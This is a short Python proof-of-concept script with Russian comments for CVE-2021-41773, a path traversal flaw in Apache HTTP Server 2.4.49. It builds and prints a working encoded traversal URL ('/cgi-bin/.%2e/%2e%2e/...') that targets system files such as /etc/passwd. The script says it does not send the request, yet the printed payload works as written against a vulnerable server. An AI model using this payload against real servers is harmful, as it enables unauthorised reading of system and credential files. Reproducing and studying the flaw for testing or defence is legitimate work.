#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
PoC для CVE-2021-41773 (Apache HTTP Server 2.4.49 Path Traversal).
Демонстрационный скрипт: формирует запрос, но НЕ отправляет его.
"""

import urllib.parse

def generate_poc(target_ip, target_port, target_file):
    """
    Формирует URL для эксплуатации CVE-2021-41773.
    Использует URL-кодирование (%.2e) для обхода проверок.
    """
    # Уязвимый путь: /cgi-bin/.%2e/%2e%2e/%2e%2e/%2e%2e/etc/passwd
    # .%2e — это закодированная точка, которая обходит проверку Apache
    traversal = ".%2e/%2e%2e/%2e%2e/%2e%2e"
    
    # Собираем полный путь к файлу (например, /etc/passwd)
    # Убираем ведущий слэш, чтобы аккуратно склеить
    file_path = target_file.lstrip('/')
    
    # Формируем итоговый путь
    malicious_path = f"/cgi-bin/{traversal}/{file_path}"
    
    # Собираем полный URL
    url = f"http://{target_ip}:{target_port}{malicious_path}"
    
    return url

def main():
    print("=" * 60)
    print("PoC для CVE-2021-41773 (Apache HTTP Server 2.4.49)")
    print("Демонстрация формирования запроса (без отправки)")
    print("=" * 60)
    
    # Ввод данных от пользователя (для демонстрации)
    target_ip = input("Введите IP-адрес цели (например, 127.0.0.1): ").strip() or "127.0.0.1"
    target_port = input("Введите порт (например, 80): ").strip() or "80"
    target_file = input("Введите путь к файлу (например, /etc/passwd): ").strip() or "/etc/passwd"
    
    # Генерируем URL
    poc_url = generate_poc(target_ip, target_port, target_file)
    
    print("\n[+] Сформирован потенциально опасный запрос:")
    print(f"    GET {poc_url}")
    print("\n[*] Данный запрос использует обход пути (Path Traversal).")
    print("[*] Если сервер уязвим (Apache 2.4.49), он может вернуть содержимое файла.")
    print("[!] Скрипт НЕ отправляет запрос. Это только демонстрация.")
    print("=" * 60)

if __name__ == "__main__":
    main()
